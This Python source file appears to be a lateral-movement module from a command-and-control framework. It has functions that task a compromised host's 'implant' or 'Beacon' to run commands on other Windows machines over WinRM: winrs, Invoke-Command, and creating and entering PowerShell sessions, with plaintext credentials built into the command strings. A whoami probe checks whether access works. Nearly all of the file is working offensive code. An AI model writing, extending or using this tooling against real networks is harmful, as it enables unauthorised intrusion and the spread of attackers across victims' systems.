"""
WinRM Execution — Execute commands over WinRM
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class WinRMExec:
    """
    WinRM execution module
    
    Methods:
    - Execute commands over WinRM
    - PowerShell remoting
    - Session management
    """
    
    @staticmethod
    def execute(implant_id: str, target: str, command: str,
                username: Optional[str] = None, password: Optional[str] = None,
                use_ssl: bool = False) -> Optional[int]:
        """
        Execute command over WinRM
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            use_ssl: Use HTTPS
            
        Returns:
            Task ID or None
        """
        proto = "https" if use_ssl else "http"
        
        if username and password:
            return manager.add_task(
                implant_id,
                f'winrs -r:{proto}://{target} -u:{username} -p:{password} "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'winrs -r:{proto}://{target} "{command}"'
            )
    
    @staticmethod
    def execute_powershell(implant_id: str, target: str, command: str,
                           username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Execute PowerShell command over WinRM
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: PowerShell command
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WinRMExec.execute(
            implant_id, target,
            f'powershell -command "{command}"',
            username, password
        )
    
    @staticmethod
    def invoke_command(implant_id: str, target: str, command: str,
                       username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Invoke command using Invoke-Command
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if username and password:
            return manager.add_task(
                implant_id,
                f'powershell -command "Invoke-Command -ComputerName {target} -Credential (New-Object PSCredential(\'{username}\', (ConvertTo-SecureString \'{password}\' -AsPlainText -Force))) -ScriptBlock {{{command}}}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "Invoke-Command -ComputerName {target} -ScriptBlock {{{command}}}"'
            )
    
    @staticmethod
    def new_session(implant_id: str, target: str, session_name: str,
                    username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Create a new WinRM session
        
        Args:
            implant_id: Beacon ID
            target: Target system
            session_name: Session name
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if username and password:
            return manager.add_task(
                implant_id,
                f'powershell -command "New-PSSession -ComputerName {target} -Name {session_name} -Credential (New-Object PSCredential(\'{username}\', (ConvertTo-SecureString \'{password}\' -AsPlainText -Force)))"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "New-PSSession -ComputerName {target} -Name {session_name}"'
            )
    
    @staticmethod
    def enter_session(implant_id: str, target: str, session_name: str) -> Optional[int]:
        """
        Enter a WinRM session
        
        Args:
            implant_id: Beacon ID
            target: Target system
            session_name: Session name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Enter-PSSession -Name {session_name}"'
        )
    
    @staticmethod
    def remove_session(implant_id: str, session_name: str) -> Optional[int]:
        """
        Remove a WinRM session
        
        Args:
            implant_id: Beacon ID
            session_name: Session name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Remove-PSSession -Name {session_name}"'
        )
    
    @staticmethod
    def check_access(implant_id: str, target: str, username: Optional[str] = None,
                     password: Optional[str] = None) -> bool:
        """
        Check WinRM access to target
        
        Args:
            implant_id: Beacon ID
            target: Target system
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            True if access successful
        """
        task_id = WinRMExec.execute(implant_id, target, "whoami", username, password)
        if not task_id:
            return False
        
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if result and result[0][0]:
            return "Access denied" not in result[0][0]
        return False
